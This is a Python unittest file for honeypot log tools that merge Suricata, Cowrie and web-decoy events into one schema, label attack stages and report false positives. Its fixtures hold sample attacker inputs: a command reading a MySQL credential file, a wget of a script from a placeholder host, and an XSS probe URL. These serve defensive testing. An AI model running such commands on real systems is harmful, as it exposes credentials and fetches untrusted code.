"""tools/unify_logs.py and tools/fp_check.py: one schema for every log, FP report verdicts."""
import contextlib
import importlib.util
import io
import json
from pathlib import Path
import sqlite3
import sys
import tempfile
import unittest

TOOLS = Path(__file__).resolve().parent.parent / "tools"


def load(name):
    spec = importlib.util.spec_from_file_location(name, TOOLS / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


unify = load("unify_logs")
fp = load("fp_check")


def write(path: Path, rows):
    path.write_text("".join(json.dumps(r) + "\n" for r in rows) + "not json\n", encoding="utf-8")
    return path


class UnifyTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.d = Path(self.tmp.name)
        ip = "203.0.113.9"
        self.files = {
            "eve": write(self.d / "eve.json", [
                {"timestamp": "2026-12-12T10:00:00+00:00", "event_type": "alert", "src_ip": ip, "app_proto": "http",
                 "alert": {"signature_id": 2009714, "signature": "ET WEB_SERVER Script tag in URI Possible Cross Site Scripting Attempt",
                           "category": "Web Application Attack", "severity": 1, "metadata": {"signature_severity": ["Major"]}},
                 "http": {"url": "/?s=<script>"}},
                {"timestamp": "2026-12-12T09:59:00+00:00", "event_type": "alert", "src_ip": ip,
                 "alert": {"signature_id": 2020338, "signature": "ET SCAN WPScan User Agent", "severity": 1}},
                {"event_type": "flow", "src_ip": ip}]),
            "decisions": write(self.d / "decisions.jsonl", [
                {"start_time": "2026-12-12T10:00:01+00:00", "source_ip": ip, "protocol": "http", "action": "redirect_web",
                 "risk_score": 40, "signature_id": 2009714, "reason": "severity=1:+35"}]),
            "web": write(self.d / "web.jsonl", [
                {"timestamp": "2026-12-12T10:00:05+00:00", "event": "rabbit_hole.web", "source_ip": ip, "session_id": "s1",
                 "path": "/wp-config.php~", "node_id": "wp-config-tilde", "category": "config", "action": "read_file",
                 "status": 200, "depth": 2, "followed_clue": True, "clue_choices": [{"slot": "store", "by": "jev"}],
                 "knobs": {"naming": "bak"}, "knobs_by": {"naming": "jev"}},
                {"timestamp": "2026-12-12T10:00:09+00:00", "event": "rabbit_hole.web", "source_ip": ip, "session_id": "s1",
                 "path": "/wp-content/uploads/x.sql", "node_id": "wp-uploads-db", "category": "data", "action": "read_file",
                 "status": 200, "depth": 3, "followed_clue": True}]),
            "cowrie": write(self.d / "cowrie.json", [
                {"timestamp": "2026-12-12T10:01:00+00:00", "eventid": "cowrie.command.input", "src_ip": ip, "session": "c1",
                 "input": "cat /etc/mysql/debian.cnf"},
                {"timestamp": "2026-12-12T10:01:05+00:00", "eventid": "cowrie.command.input", "src_ip": ip, "session": "c1",
                 "input": "wget http://x/y.sh"}]),
            "plan": write(self.d / "plan.jsonl", [
                {"timestamp": "2026-12-12T10:00:03+00:00", "event": "rabbit_hole.plan", "source_ip": ip, "goal": "credential_hunting",
                 "decided": ["wp-debug-log.config"], "knobs": [], "low": [{}], "latency_ms": 41}]),
        }

    def tearDown(self):
        self.tmp.cleanup()

    def run_tool(self, *extra):
        out = self.d / "unified.jsonl"
        args = [f"--{k}={v}" for k, v in self.files.items()] + [f"--out={out}", *extra]
        with contextlib.redirect_stderr(io.StringIO()):
            unify.main(args)
        return [json.loads(line) for line in out.read_text().splitlines()]

    def test_every_source_lands_in_one_schema_in_time_order(self):
        events = self.run_tool()
        self.assertEqual(len(events), 8)
        self.assertTrue(all(e["schema"] == "trap.event.v1" and set(e) == set(events[0]) for e in events))
        self.assertEqual([e["ts"] for e in events], sorted(e["ts"] for e in events))
        self.assertEqual({e["source"] for e in events},
                         {"suricata", "decision_engine", "web_decoy", "cowrie", "jev_planner"})

    def test_stages(self):
        by_target = {e["target"]: e["stage"] for e in self.run_tool() if e["target"]}
        self.assertEqual(by_target["/?s=<script>"], "exploit")
        self.assertEqual(by_target["/wp-config.php~"], "credential")
        self.assertEqual(by_target["/wp-content/uploads/x.sql"], "collection")
        self.assertEqual(by_target["cat /etc/mysql/debian.cnf"], "credential")
        self.assertEqual(by_target["wget http://x/y.sh"], "persistence")

    def test_addresses_become_pseudonyms_unless_kept(self):
        events = self.run_tool()
        self.assertEqual(len({e["attacker"] for e in events}), 1)
        self.assertRegex(events[0]["attacker"], r"^A-[0-9a-f]{6}$")
        self.assertNotIn("203.0.113.9", json.dumps(events))
        self.assertEqual(self.run_tool("--keep-ip")[0]["attacker"], "203.0.113.9")

    def test_sqlite_summary(self):
        db = self.d / "trap.db"
        self.run_tool(f"--sqlite={db}")
        row = sqlite3.connect(db).execute(
            "SELECT events, decoy_events, followed_clues, max_depth, max_risk FROM attacker_summary").fetchone()
        self.assertEqual(row, (8, 2, 2, 3, 40.0))


class FpReportTests(unittest.TestCase):
    def test_verdicts(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            eve = write(d / "eve.json", [{"event_type": "alert", "src_ip": "10.0.0.5", "http": {"url": "/?s=O'Reilly"},
                                          "alert": {"signature_id": 2006446, "signature": "SQLi", "category": "x", "severity": 1}}])
            ok = write(d / "ok.jsonl", [{"source_ip": "10.0.0.5", "action": "monitor", "risk_score": 20}])
            bad = write(d / "bad.jsonl", [{"source_ip": "10.0.0.5", "action": "redirect_web", "risk_score": 40}])
            with contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(fp.main(["report", "--ip", "10.0.0.5", "--eve", str(eve), "--decisions", str(ok)]), 0)
            self.assertIn("WARN", out.getvalue())
            self.assertIn("| 2006446 | 1 |", out.getvalue())
            with contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(fp.main(["report", "--ip", "10.0.0.5", "--eve", str(eve), "--decisions", str(bad)]), 1)
            self.assertIn("FAIL", out.getvalue())


if __name__ == "__main__":
    unittest.main()
